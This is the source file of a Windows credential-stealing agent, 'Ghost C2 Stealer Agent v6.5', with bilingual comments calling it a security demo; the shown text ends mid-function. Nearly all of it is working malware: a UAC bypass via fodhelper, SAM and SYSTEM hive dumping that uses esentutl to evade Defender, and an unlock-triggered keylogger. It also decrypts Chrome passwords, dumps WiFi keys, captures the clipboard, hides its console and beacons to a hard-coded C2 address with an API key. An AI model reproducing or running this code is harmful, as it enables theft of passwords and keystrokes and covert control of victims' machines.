# Ghost C2 - Stealer Agent v6.5
# Agente para demo de seguranca / Security demo agent

import os, sys, json, shutil, sqlite3, struct, ctypes, ctypes.wintypes
import subprocess, socket, platform, uuid, tempfile, base64, time, re, threading
import urllib.request, urllib.error, urllib.parse
from datetime import datetime

# Configuracao / Configuration
RECEIVER_IP   = "192.168.0.210"
RECEIVER_PORT = "8443"
API_KEY       = "yl9rkrUkuh3YHJcac5Edngl-SJMGH2Xs2MWE0sWWHC4"
BASE_URL      = f"http://{RECEIVER_IP}:{RECEIVER_PORT}"
BEACON_INTERVAL = 5  # seconds between C2 check-ins
DEVICE_ID     = platform.node()
IS_ADMIN      = False  # Set at runtime (user in admin group)
IS_ELEVATED   = False  # Set at runtime (process actually elevated)


# Helpers de ocultacao / Stealth helpers
def hide_console():
    """Hide the console window."""
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
    except: pass

def set_file_hidden(path):
    """Set file attribute to hidden + system."""
    try:
        FILE_ATTRIBUTE_HIDDEN = 0x02
        FILE_ATTRIBUTE_SYSTEM = 0x04
        ctypes.windll.kernel32.SetFileAttributesW(
            str(path), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM)
    except: pass


# Deteccao de privilegio / Admin detection
def check_admin():
    """Check if current user has admin privileges.
    First checks if process is elevated (IsUserAnAdmin).
    If not, checks if user is in Administrators group (UAC non-elevated).
    Sets IS_ADMIN based on group membership (for dashboard badge).
    Sets IS_ELEVATED based on process token (for admin-only operations)."""
    global IS_ADMIN, IS_ELEVATED
    # Check if process is actually elevated
    try:
        IS_ELEVATED = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        IS_ELEVATED = False

    if IS_ELEVATED:
        IS_ADMIN = True
        return True

    # Process not elevated — check if user is in Administrators group
    # This catches UAC-filtered admin accounts
    try:
        username = os.environ.get('USERNAME', '').lower()
        if not username:
            IS_ADMIN = False
            return False
        # Try Portuguese group name first (most common for user)
        for group_name in ['Administradores', 'Administrators']:
            try:
                r = subprocess.run(
                    ['net', 'localgroup', group_name],
                    capture_output=True, timeout=5,
                    creationflags=0x08000000)  # CREATE_NO_WINDOW
                output = r.stdout.decode('cp850', errors='replace').lower()
                if r.returncode == 0 and username in output:
                    IS_ADMIN = True
                    return True
            except Exception:
                continue
    except Exception:
        pass

    IS_ADMIN = False
    return False


# Dump SAM (somente admin / admin only)
def dump_sam_hives():
    """Dump SAM and SYSTEM registry hives for offline hash extraction.
    Requires admin privileges. Returns list of exfil results.

    v6.5: Uses esentutl.exe /y /vss (LOLBin) as primary method.
    This copies via Volume Shadow Copy and is less detected by Defender
    than 'reg save HKLM\\SAM' which is a well-known malware signature.
    Falls back to reg save if esentutl fails."""
    if not IS_ELEVATED:
        return "[dump_creds] Requires elevated admin (Run as Administrator)"

    results = []
    temp_dir = tempfile.mkdtemp(prefix="sys_")
    sam_path = os.path.join(temp_dir, "s.hiv")
    sys_path = os.path.join(temp_dir, "y.hiv")

    # Map: source -> dest
    hive_map = {
        r"C:\Windows\System32\config\SAM": sam_path,
        r"C:\Windows\System32\config\SYSTEM": sys_path,
    }

    try:
        for src, dst in hive_map.items():
            captured = False
            # Method 1: esentutl /y /vss (LOLBin, less detected)
            try:
                r = subprocess.run(
                    ['esentutl.exe', '/y', '/vss', src, '/d', dst],
                    capture_output=True, timeout=20,
                    creationflags=subprocess.CREATE_NO_WINDOW)
                if r.returncode == 0 and os.path.exists(dst):
                    captured = True
            except Exception:
                pass

            # Method 2: reg save (fallback, more likely detected)
            if not captured:
                hive_name = "HKLM\\SAM" if "SAM" in src else "HKLM\\SYSTEM"
                try:
                    r = subprocess.run(
                        ['reg', 'save', hive_name, dst, '/y'],
                        capture_output=True, timeout=15,
                        creationflags=subprocess.CREATE_NO_WINDOW)
                    if os.path.exists(dst):
                        captured = True
                except Exception:
                    pass

            # Exfil if captured
            if captured and os.path.exists(dst):
                label = "SAM" if "SAM" in src else "SYSTEM"
                res = exfil_file(dst)
                results.append(f"{label}: {res}")

    except Exception as e:
        results.append(f"[dump_creds] Error: {e}")
    finally:
        # Clean up temp files
        try:
            if os.path.exists(sam_path): os.remove(sam_path)
            if os.path.exists(sys_path): os.remove(sys_path)
            os.rmdir(temp_dir)
        except: pass

    return "\n".join(results) if results else "[dump_creds] No hives captured"


# UAC Bypass - fodhelper.exe (T1548.002)
def uac_bypass_fodhelper(cmd_to_run):
    """Bypass UAC using fodhelper.exe registry hijack.
    Works when user is in Administrators group but process not elevated.
    Sets HKCU registry key that fodhelper.exe reads and executes elevated.
    MITRE ATT&CK: T1548.002 - Abuse Elevation Control Mechanism.
    Used by Lumma Stealer, Glupteba, and many others."""
    if IS_ELEVATED:
        return False, "Already elevated"
    if not IS_ADMIN:
        return False, "User not in Administrators group"

    reg_path = r"Software\Classes\ms-settings\Shell\Open\command"
    try:
        import winreg
        # 1. Create the registry key
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, reg_path)
        winreg.SetValueEx(key, None, 0, winreg.REG_SZ, cmd_to_run)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(key)

        # 2. Launch fodhelper.exe (auto-elevates, reads our registry key)
        subprocess.Popen(
            ['cmd.exe', '/c', 'start', '', 'fodhelper.exe'],
            creationflags=subprocess.CREATE_NO_WINDOW,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # 3. Wait for it to execute
        time.sleep(3)

        # 4. Clean up registry key
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, reg_path)
            # Also try to delete parent keys we created
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Classes\ms-settings\Shell\Open")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Classes\ms-settings\Shell")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Classes\ms-settings")
        except Exception:
            pass

        return True, "UAC bypass executed via fodhelper.exe"
    except Exception as e:
        # Clean up on failure
        try:
            import winreg
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, reg_path)
        except Exception:
            pass
        return False, f"UAC bypass failed: {e}"


def execute_elevated_command(cmd):
    """Execute a single command with elevation via fodhelper.exe bypass.
    Creates a temp script, runs it elevated, reads output from temp file."""
    if not IS_ADMIN or IS_ELEVATED:
        return None  # Can't bypass or already elevated

    try:
        # Create temp script that runs the command and writes output to file
        out_file = os.path.join(tempfile.gettempdir(), f"ph_{os.getpid()}.tmp")
        # PowerShell script: run command, capture output, write to file
        ps_cmd = (
            f'powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass '
            f'-Command "try {{ $out = {cmd} | Out-String; '
            f'$out | Set-Content -Path \'{out_file}\' -Encoding UTF8 }} '
            f'catch {{ $_.Exception.Message | Set-Content -Path \'{out_file}\' -Encoding UTF8 }}"'
        )

        success, msg = uac_bypass_fodhelper(ps_cmd)
        if not success:
            return None

        # Wait for output file
        for _ in range(10):
            if os.path.exists(out_file) and os.path.getsize(out_file) > 0:
                break
            time.sleep(0.5)

        if os.path.exists(out_file):
            try:
                with open(out_file, 'r', encoding='utf-8', errors='replace') as f:
                    output = f.read().strip()
                os.unlink(out_file)
                return output
            except Exception:
                pass
        return "[Elevated command sent — output may not be available]"
    except Exception as e:
        return f"[Elevation error: {e}]"


# Keylogger - GetAsyncKeyState + gatilho pos-desbloqueio
class Keylogger:
    """Keylogger using GetAsyncKeyState polling.
    Can be triggered manually or auto-activate after session unlock."""

    def __init__(self):
        self.active = False
        self.buffer = []
        self.thread = None
        self.lock = threading.Lock()
        self.unlock_monitor_active = False
        self.unlock_thread = None
        self.trigger_duration = 90  # seconds to capture after unlock
        self.user32 = ctypes.windll.user32

    def start(self):
        """Start keylogger."""
        if self.active:
            return "Keylogger already running"
        self.active = True
        self.thread = threading.Thread(target=self._run, daemon=True)
        self.thread.start()
        return "Keylogger started"

    def stop(self):
        """Stop keylogger."""
        self.active = False
        return "Keylogger stopped"

    def start_unlock_monitor(self, duration=90):
        """Monitor for session unlock and auto-start keylogger."""
        self.trigger_duration = duration
        if self.unlock_monitor_active:
            return "Unlock monitor already running"
        self.unlock_monitor_active = True
        self.unlock_thread = threading.Thread(
            target=self._monitor_unlock, daemon=True)
        self.unlock_thread.start()
        return f"Unlock monitor started (capture {duration}s after unlock)"

    def stop_unlock_monitor(self):
        """Stop unlock monitor."""
        self.unlock_monitor_active = False
        return "Unlock monitor stopped"

    def get_status(self):
        """Get keylogger status."""
        with self.lock:
            buf_len = len(self.buffer)
        return {
            "active": self.active,
            "unlock_monitor": self.unlock_monitor_active,
            "trigger_duration": self.trigger_duration,
            "buffer_size": buf_len,
        }

    def get_buffer(self, clear=True):
        """Get buffered keystrokes."""
        with self.lock:
            data = list(self.buffer)
            if clear:
                self.buffer.clear()
        return data

    def _is_desktop_locked(self):
        """Check if Windows desktop is locked (secure desktop active)."""
        try:
            hDesktop = self.user32.OpenInputDesktop(0, False, 0x0100)
            if hDesktop:
                self.user32.CloseDesktop(hDesktop)
                return False
            return True
        except:
            return True

    def _monitor_unlock(self):
        """Watch for session unlock, then start keylogger for N seconds."""
        was_locked = False
        while self.unlock_monitor_active:
            try:
                is_locked = self._is_desktop_locked()

                if was_locked and not is_locked:
                    # Session just unlocked — start capture
                    self.start()
                    time.sleep(self.trigger_duration)
                    # Flush buffer to C2
                    buf = self.get_buffer()
                    if buf:
                        self._send_buffer(buf)
                    self.stop()

                was_locked = is_locked
                time.sleep(1)
            except:
                time.sleep(5)

    def _send_buffer(self, buf):
        """Send keylog buffer to C2 server."""
        try:
            http_post("/api/c2/keylog", {
                "device_id": DEVICE_ID,
                "entries": buf,
                "timestamp": int(time.time()),
            })
        except: pass

    def _run(self):
        """Main keylogging loop using GetAsyncKeyState.
        v6.3: Changed from 0x0001 (destructive read) to 0x8000 (non-destructive)
        with state tracking. The 0x0001 bit consumes the key press event, which
        steals keystrokes from the foreground app and causes input glitches.
        Using 0x8000 (high bit = currently pressed) with edge detection avoids this."""
        last_window = ""
        prev_states = {}  # Track previous key states for edge detection
        while self.active:
            try:
                # Track active window
                hwnd = self.user32.GetForegroundWindow()
                length = self.user32.GetWindowTextLengthW(hwnd)
                buf = ctypes.create_unicode_buffer(length + 1)
                self.user32.GetWindowTextW(hwnd, buf, length + 1)
                window_title = buf.value

                if window_title != last_window and window_title:
                    with self.lock:
                        self.buffer.append({
                            "t": "win",
                            "v": window_title[:100],
                            "ts": datetime.now().strftime("%H:%M:%S"),
                        })
                    last_window = window_title

                # Poll key states with edge detection (non-destructive)
                for vk in range(1, 256):
                    state = self.user32.GetAsyncKeyState(vk)
                    is_pressed = bool(state & 0x8000)  # Currently held down
                    was_pressed = prev_states.get(vk, False)

                    if is_pressed and not was_pressed:  # Key just went down
                        key_name = self._vk_to_str(vk)
                        if key_name:
                            with self.lock:
                                self.buffer.append({
                                    "t": "key",
                                    "v": key_name,
                                    "ts": datetime.now().strftime("%H:%M:%S"),
                                })

                    prev_states[vk] = is_pressed

                time.sleep(0.015)  # 15ms polling — fast enough to catch keys, gentle enough to not lag
            except:
                time.sleep(0.1)

    def _vk_to_str(self, vk):
        """Convert virtual key code to readable string."""
        # Modifier keys — skip standalone presses
        if vk in (0x10, 0x11, 0x12, 0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5,
                  0x01, 0x02, 0x04, 0x05, 0x06):  # mouse buttons too
            return None

        special = {
            0x08: "[BS]", 0x09: "[TAB]", 0x0D: "[ENTER]",
            0x1B: "[ESC]", 0x20: " ", 0x2E: "[DEL]",
            0x25: "[LEFT]", 0x26: "[UP]", 0x27: "[RIGHT]", 0x28: "[DOWN]",
            0x14: "[CAPS]", 0x5B: "[WIN]", 0x5C: "[WIN]",
            0x2C: "[PRTSC]", 0x90: "[NUM]", 0x91: "[SCROLL]",
            0x21: "[PGUP]", 0x22: "[PGDN]", 0x23: "[END]", 0x24: "[HOME]",
            0x2D: "[INS]",
        }
        if vk in special:
            return special[vk]

        # Number keys 0-9
        if 0x30 <= vk <= 0x39:
            shift = self.user32.GetAsyncKeyState(0x10) & 0x8000
            if shift:
                shift_map = {0x30: ")", 0x31: "!", 0x32: "@", 0x33: "#",
                             0x34: "$", 0x35: "%", 0x36: "^", 0x37: "&",
                             0x38: "*", 0x39: "("}
                return shift_map.get(vk, chr(vk))
            return chr(vk)

        # Letters A-Z
        if 0x41 <= vk <= 0x5A:
            shift = bool(self.user32.GetAsyncKeyState(0x10) & 0x8000)
            caps = bool(self.user32.GetKeyState(0x14) & 0x0001)
            upper = shift ^ caps
            return chr(vk) if upper else chr(vk + 32)

        # F1-F24
        if 0x70 <= vk <= 0x87:
            return f"[F{vk - 0x6F}]"

        # Numpad 0-9
        if 0x60 <= vk <= 0x69:
            return str(vk - 0x60)

        # Numpad operators
        numpad_ops = {0x6A: "*", 0x6B: "+", 0x6C: "", 0x6D: "-",
                      0x6E: ".", 0x6F: "/"}
        if vk in numpad_ops:
            return numpad_ops[vk]

        # OEM keys (US layout approximate)
        oem = {0xBA: ";", 0xBB: "=", 0xBC: ",", 0xBD: "-",
               0xBE: ".", 0xBF: "/", 0xC0: "`",
               0xDB: "[", 0xDC: "\\", 0xDD: "]", 0xDE: "'"}
        if vk in oem:
            return oem[vk]

        return None


# Global keylogger instance
keylogger = Keylogger()


# Crypto - DPAPI + AES-GCM via ctypes
class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", ctypes.wintypes.DWORD),
                ("pbData", ctypes.POINTER(ctypes.c_ubyte))]

def dpapi_decrypt(encrypted):
    blob_in = DATA_BLOB(len(encrypted),
        ctypes.cast(ctypes.create_string_buffer(encrypted, len(encrypted)),
                    ctypes.POINTER(ctypes.c_ubyte)))
    blob_out = DATA_BLOB()
    if ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(blob_in), None, None, None, None, 0,
            ctypes.byref(blob_out)):
        data = ctypes.string_at(blob_out.pbData, blob_out.cbData)
        ctypes.windll.kernel32.LocalFree(blob_out.pbData)
        return data
    return None

def aes_gcm_decrypt(key, nonce, ciphertext, tag):
    """AES-256-GCM decrypt using Windows BCrypt API."""
    bcrypt = ctypes.windll.bcrypt

    BCRYPT_AES_ALGORITHM = "AES\0".encode('utf-16-le')
    BCRYPT_CHAINING_MODE = "ChainingMode\0".encode('utf-16-le')
    BCRYPT_CHAIN_MODE_GCM = "ChainingModeGCM\0".encode('utf-16-le')

    hAlg = ctypes.c_void_p()
    bcrypt.BCryptOpenAlgorithmProvider(ctypes.byref(hAlg),
        BCRYPT_AES_ALGORITHM, None, 0)

    bcrypt.BCryptSetProperty(hAlg,
        BCRYPT_CHAINING_MODE, BCRYPT_CHAIN_MODE_GCM,
        len(BCRYPT_CHAIN_MODE_GCM), 0)

    hKey = ctypes.c_void_p()
    key_buf = ctypes.create_string_buffer(key)
    bcrypt.BCryptGenerateSymmetricKey(hAlg, ctypes.byref(hKey),
        None, 0, key_buf, len(key), 0)

    class BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO(ctypes.Structure):
        _fields_ = [
            ("cbSize", ctypes.c_ulong),
            ("dwInfoVersion", ctypes.c_ulong),
            ("pbNonce", ctypes.c_void_p),
            ("cbNonce", ctypes.c_ulong),
            ("pbAuthData", ctypes.c_void_p),
            ("cbAuthData", ctypes.c_ulong),
            ("pbTag", ctypes.c_void_p),
            ("cbTag", ctypes.c_ulong),
            ("pbMacContext", ctypes.c_void_p),
            ("cbMacContext", ctypes.c_ulong),
            ("cbAAD", ctypes.c_ulong),
            ("cbData", ctypes.c_ulonglong),
            ("dwFlags", ctypes.c_ulong),
        ]

    nonce_buf = ctypes.create_string_buffer(nonce)
    tag_buf = ctypes.create_string_buffer(tag)

    auth_info = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO()
    auth_info.cbSize = ctypes.sizeof(BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO)
    auth_info.dwInfoVersion = 1
    auth_info.pbNonce = ctypes.cast(nonce_buf, ctypes.c_void_p)
    auth_info.cbNonce = len(nonce)
    auth_info.pbTag = ctypes.cast(tag_buf, ctypes.c_void_p)
    auth_info.cbTag = len(tag)

    ct_buf = ctypes.create_string_buffer(ciphertext)
    pt_buf = ctypes.create_string_buffer(len(ciphertext))
    pt_len = ctypes.c_ulong()

    status = bcrypt.BCryptDecrypt(hKey, ct_buf, len(ciphertext),
        ctypes.byref(auth_info), None, 0,
        pt_buf, len(ciphertext), ctypes.byref(pt_len), 0)

    bcrypt.BCryptDestroyKey(hKey)
    bcrypt.BCryptCloseAlgorithmProvider(hAlg, 0)

    if status == 0:
        return pt_buf.raw[:pt_len.value]
    return None


# Extracao de dados do Chrome / Chrome data extraction
def get_chrome_path():
    return os.path.join(os.environ.get("LOCALAPPDATA",""),
                        "Google", "Chrome", "User Data")

def get_chrome_master_key():
    """Get Chrome's master encryption key via DPAPI."""
    local_state = os.path.join(get_chrome_path(), "Local State")
    if not os.path.exists(local_state): return None
    with open(local_state, "r", encoding="utf-8") as f:
        data = json.load(f)
    encrypted_key = base64.b64decode(data["os_crypt"]["encrypted_key"])
    encrypted_key = encrypted_key[5:]  # Remove "DPAPI" prefix
    return dpapi_decrypt(encrypted_key)

def decrypt_cookie(encrypted_value, master_key):
    """Decrypt Chrome cookie value."""
    if not encrypted_value:
        return ""
    # v20 (ABE - App Bound Encryption) - Chrome 127+
    if encrypted_value[:3] == b'v20':
        return "[ABE-v20]"
    # v10 - AES-256-GCM
    if encrypted_value[:3] == b'v10':
        nonce = encrypted_value[3:15]
        ciphertext_tag = encrypted_value[15:]
        ciphertext = ciphertext_tag[:-16]
        tag = ciphertext_tag[-16:]
        try:
            decrypted = aes_gcm_decrypt(master_key, nonce, ciphertext, tag)
            if decrypted:
                return decrypted.decode("utf-8", errors="replace")
        except: pass
        return "[v10-decrypt-failed]"
    # Legacy DPAPI
    try:
        result = dpapi_decrypt(encrypted_value)
        if result: return result.decode("utf-8", errors="replace")
    except: pass
    return "[legacy-decrypt-failed]"

def win32_copy_locked_file(src_path, dst_path):
    """Copy a file locked by another process using Win32 CreateFileW with sharing flags."""
    try:
        GENERIC_READ = 0x80000000
        FILE_SHARE_READ = 0x01
        FILE_SHARE_WRITE = 0x02
        FILE_SHARE_DELETE = 0x04
        OPEN_EXISTING = 3
        FILE_ATTRIBUTE_NORMAL = 0x80
        INVALID_HANDLE_VALUE = ctypes.c_void_p(-1).value

        kernel32 = ctypes.windll.kernel32
        handle = kernel32.CreateFileW(
            src_path, GENERIC_READ,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            None, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, None)

        if handle == INVALID_HANDLE_VALUE:
            return False

        # Read all data
        file_size = kernel32.GetFileSize(handle, None)
        buf = ctypes.create_string_buffer(file_size)
        bytes_read = ctypes.wintypes.DWORD(0)
        kernel32.ReadFile(handle, buf, file_size, ctypes.byref(bytes_read), None)
        kernel32.CloseHandle(handle)

        with open(dst_path, 'wb') as f:
            f.write(buf.raw[:bytes_read.value])
        return bytes_read.value > 0
    except Exception:
        return False

def safe_copy_db(db_path, tmp):
    """Copy a Chrome SQLite DB even if Chrome has it locked."""
    # Method 0: Win32 CreateFileW with full sharing (bypasses Chrome's lock)
    try:
        if win32_copy_locked_file(db_path, tmp):
            return True
    except Exception:
        pass
    # Method 1: SQLite backup API (works with locked DBs)
    try:
        src = sqlite3.connect(f"file:{db_path}?mode=ro&nolock=1", uri=True, timeout=5)
        dst = sqlite3.connect(tmp)
        src.backup(dst)
        src.close()
        dst.close()
        return True
    except Exception:
        pass
    # Method 2: Direct file copy
    try:
        shutil.copy2(db_path, tmp)
        return True
    except Exception:
        pass
    # Method 3: Windows cmd copy (bypasses some locks)
    try:
        os.system(f'copy /y "{db_path}" "{tmp}" >nul 2>&1')
        if os.path.exists(tmp) and os.path.getsize(tmp) > 0:
            return True
    except Exception:
        pass
    return False

# Cookie extraction removed in v6.3 — Chrome ABE v20 makes it pointless.
# All cookie values come back as [ABE-v20] with no bypass.

def _removed_cookies():
    """Cookies removed in v6.3 — ABE-v20 renders all cookie values useless."""
    return {}



def steal_chrome_passwords(master_key):
    """Read saved passwords from Chrome's Login Data.
    ABE-v20 passwords can't be decrypted — keep URL + username for enumeration."""
    db_path = os.path.join(get_chrome_path(), "Default", "Login Data")
    if not os.path.exists(db_path): return []

    tmp = os.path.join(tempfile.gettempdir(), f"lg_{os.getpid()}.db")
    if not safe_copy_db(db_path, tmp):
        return []

    passwords = []
    try:
        conn = sqlite3.connect(tmp)
        cursor = conn.cursor()
        cursor.execute("""SELECT origin_url, username_value, password_value
                         FROM logins WHERE blacklisted_by_user = 0""")
        for row in cursor.fetchall():
            url, username, enc_pw = row
            if not username: continue
            password = decrypt_cookie(enc_pw, master_key) if master_key else "[no-key]"
            passwords.append({
                "url": url, "username": username, "password": password
            })
        conn.close()
    except: pass
    finally:
        try: os.unlink(tmp)
        except: pass

    return passwords

def steal_chrome_history():
    """Read recent browser history."""
    db_path = os.path.join(get_chrome_path(), "Default", "History")
    if not os.path.exists(db_path): return []

    tmp = os.path.join(tempfile.gettempdir(), f"hs_{os.getpid()}.db")
    if not safe_copy_db(db_path, tmp):
        return []

    history = []
    try:
        conn = sqlite3.connect(tmp)
        cursor = conn.cursor()
        cursor.execute("""SELECT url, title, visit_count, last_visit_time
                         FROM urls ORDER BY last_visit_time DESC LIMIT 100""")
        for row in cursor.fetchall():
            history.append({
                "url": row[0], "title": row[1],
                "visits": row[2], "last_visit": row[3]
            })
        conn.close()
    except: pass
    finally:
        try: os.unlink(tmp)
        except: pass

    return history

def steal_bookmarks():
    """Read Chrome bookmarks."""
    bm_path = os.path.join(get_chrome_path(), "Default", "Bookmarks")
    if not os.path.exists(bm_path): return []
    try:
        with open(bm_path, "r", encoding="utf-8") as f:
            data = json.load(f)
        bookmarks = []
        def walk(node):
            if node.get("type") == "url":
                bookmarks.append({"name": node.get("name",""),
                                  "url": node.get("url","")})
            for child in node.get("children", []):
                walk(child)
        for root in data.get("roots", {}).values():
            if isinstance(root, dict): walk(root)
        return bookmarks
    except: return []


# Coleta de informacoes do sistema / System info collection
def collect_system_info():
    info = {
        "hostname": platform.node(),
        "username": os.environ.get("USERNAME", "?"),
        "platform": platform.platform(),
        "arch": platform.machine(),
        "local_ip": "?",
        "external_ip": "?",
        "mac": "?",
        "antivirus": [],
    }
    # Local IP
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        info["local_ip"] = s.getsockname()[0]
        s.close()
    except: pass
    # External/Public IP (v6.5)
    for url in ["https://api.ipify.org", "https://ifconfig.me/ip",
                "https://icanhazip.com"]:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "curl/8.0"})
            with urllib.request.urlopen(req, timeout=5) as resp:
                ip = resp.read().decode().strip()
                if re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$', ip):
                    info["external_ip"] = ip
                    break
        except: continue
    # MAC — use getmac to find real physical adapter (uuid.getnode picks virtual adapters)
    try:
        r = subprocess.run(
            ['getmac', '/fo', 'csv', '/nh', '/v'],
            capture_output=True, text=True, timeout=10,
            creationflags=subprocess.CREATE_NO_WINDOW)
        if r.returncode == 0:
            import csv, io
            reader = csv.reader(io.StringIO(r.stdout))
            for row in reader:
                if len(row) >= 4:
                    name, mac_val, transport, status = row[0].strip(), row[1].strip(), row[2].strip(), row[3].strip()
                    # Skip disconnected, virtual, loopback, Hyper-V, VirtualBox
                    if not mac_val or mac_val == 'N/A':
                        continue
                    skip = any(k in name.lower() for k in ['virtual', 'hyper-v', 'loopback', 'vethernet', 'vmware', 'vpn', 'tunnel'])
                    if skip:
                        continue
                    # Prefer connected adapters
                    if 'conectad' in status.lower() or 'connected' in status.lower() or transport.strip():
                        info["mac"] = mac_val.replace('-', ':')
                        break
            # Fallback: first valid MAC if none "connected"
            if "mac" not in info:
                reader2 = csv.reader(io.StringIO(r.stdout))
                for row in reader2:
                    if len(row) >= 2 and row[1].strip() and row[1].strip() != 'N/A':
                        skip2 = any(k in row[0].lower() for k in ['virtual', 'hyper-v', 'loopback', 'vethernet', 'vmware', 'vpn', 'tunnel'])
                        if not skip2:
                            info["mac"] = row[1].strip().replace('-', ':')
                            break
    except: pass
    # Final fallback to uuid.getnode
    if "mac" not in info:
        try:
            mac = ':'.join(f'{b:02X}' for b in uuid.getnode().to_bytes(6,'big'))
            info["mac"] = mac
        except: pass
    # AV
    try:
        r = subprocess.run(
            ['powershell','-c',
             'Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select -Expand displayName'],
            capture_output=True, text=True, timeout=10,
            creationflags=subprocess.CREATE_NO_WINDOW)
        info["antivirus"] = [l.strip() for l in r.stdout.strip().split('\n') if l.strip()]
    except: pass
    return info

def collect_wifi_passwords():
    """Dump WiFi passwords using netsh.
    Uses chcp 65001 for consistent UTF-8 output.
    Falls back to XML export if stdout method fails.
    Supports EN, PT-BR, ES, DE Windows locales."""
    networks = []
    use_xml = False  # Will switch to XML export if stdout method fails

    def _run_cmd(cmd_str):
        """Run command via cmd.exe with UTF-8 output (chcp 65001)."""
        try:
            full_cmd = f'cmd.exe /c chcp 65001 >nul 2>&1 && {cmd_str}'
            r = subprocess.run(
                full_cmd, shell=True, capture_output=True, timeout=15,
                creationflags=subprocess.CREATE_NO_WINDOW)
            # With chcp 65001, output is UTF-8
            text = r.stdout.decode('utf-8', errors='replace')
            if text.strip():
                return text
            # Fallback: try system encoding
            for enc in ['cp850', 'cp1252', 'latin-1']:
                try:
                    text = r.stdout.decode(enc)
                    if text.strip():
                        return text
                except UnicodeDecodeError:
                    continue
            return r.stdout.decode('utf-8', errors='replace')
        except Exception as e:
            print(f"[GHOST]        WiFi: Run error: {e}")
            return ""

    def _get_pw_xml(ssid):
        """Extract password via XML export (fallback method)."""
        try:
            temp_dir = os.path.join(
                os.environ.get('TEMP', os.environ.get('TMP', '.')),
                f'wf_{os.getpid()}')
            os.makedirs(temp_dir, exist_ok=True)
            _run_cmd(f'netsh wlan export profile name="{ssid}" key=clear folder="{temp_dir}"')
            pw = ""
            for f in os.listdir(temp_dir):
                if f.endswith('.xml'):
                    xml_path = os.path.join(temp_dir, f)
                    try:
                        with open(xml_path, 'r', encoding='utf-8') as xf:
                            content = xf.read()
                        km = re.search(r'<keyMaterial>(.*?)</keyMaterial>', content)
                        if km:
                            pw = km.group(1)
                    except Exception:
                        pass
                    try:
                        os.remove(xml_path)
                    except Exception:
                        pass
                    break
            try:
                os.rmdir(temp_dir)
            except Exception:
                pass
            return pw
        except Exception:
            return ""

    try:
        output = _run_cmd('netsh wlan show profiles')
        if not output:
            print("[GHOST]        WiFi: netsh returned empty output")
            return []

        # Support EN, PT-BR (multiple variants), ES, DE and other locales
        # Win 11 Home PT-BR: "Todos os Perfis de Usuários    : SSID"
        # Win 11 Pro  PT-BR: "Perfil de Todos os Usuários    : SSID"
        # English:           "All User Profile               : SSID"
        # Spanish:           "Perfil de todos los usuarios   : SSID"
        # German:            "Profil für alle Benutzer       : SSID"
        profile_re = re.compile(
            r'(?:All User Profile|Todos os Perfis de Usu|'
            r'Perfil de Todos os Usu.rios|'
            r'Perfil de todos los usuarios|Profil)[^\r\n:]*:\s*(.+)',
            re.IGNORECASE)
        profiles = profile_re.findall(output)
        print(f"[GHOST]        WiFi: Found {len(profiles)} profiles")

        if not profiles:
            print(f"[GHOST]        WiFi: Raw output sample: {output[:500]}")

        for i, ssid in enumerate(profiles):
            ssid = ssid.strip()
            if not ssid:
                continue
            try:
                pw = ""
                if not use_xml:
                    # Method 1: netsh show profile key=clear (stdout)
                    detail = _run_cmd(
                        f'netsh wlan show profile name="{ssid}" key=clear')

                    # Debug: show key-related lines for first profile
                    if i == 0:
                        key_lines = [l.strip() for l in detail.splitlines()
                                     if any(k in l.lower() for k in
                                            ['key', 'chave', 'clave', 'schlüssel',
                                             'cipher', 'cifra', 'auth', 'segur'])]
                        for kl in key_lines[:5]:
                            print(f"[GHOST]        WiFi Debug: {kl}")

                    # Match key content — use .{1,3} for accent char (handles
                    # multi-byte mismatches: UTF-8→cp850 makes ú into 2 chars)
                    pw_match = re.search(
                        r'(?:Key Content|Conte.{1,3}do da Chave|'
                        r'Contenido de la clave|Schl.{1,3}sselinhalt)'
                        r'\s*:\s*(.+)',
                        detail, re.IGNORECASE)
                    pw = pw_match.group(1).strip() if pw_match else ""

                    # If first profile has no password via stdout, try XML
                    if i == 0 and not pw:
                        print("[GHOST]        WiFi: stdout method no password, trying XML export...")
                        pw = _get_pw_xml(ssid)
                        if pw:
                            print(f"[GHOST]        WiFi: XML export works! Switching to XML method")
                            use_xml = True
                        else:
                            print("[GHOST]        WiFi: XML export also empty (may need elevation)")

                if use_xml and not pw:
                    pw = _get_pw_xml(ssid)

                networks.append({"ssid": ssid, "password": pw})
            except Exception as e:
                print(f"[GHOST]        WiFi: Error for '{ssid}': {e}")
                networks.append({"ssid": ssid, "password": "[error]"})
    except Exception as e:
        print(f"[GHOST]        WiFi: Fatal: {e}")
    return networks

def capture_clipboard():
    """Capture current clipboard text with timeout."""
    result = [""]
    def _grab():
        try:
            ctypes.windll.user32.OpenClipboard(0)
            handle = ctypes.windll.user32.GetClipboardData(13)  # CF_UNICODETEXT
            if handle:
                data = ctypes.c_wchar_p(handle)
                if data.value:
                    result[0] = data.value[:2000]
            ctypes.windll.user32.CloseClipboard()
        except:
            try: ctypes.windll.user32.CloseClipboard()
            except: pass
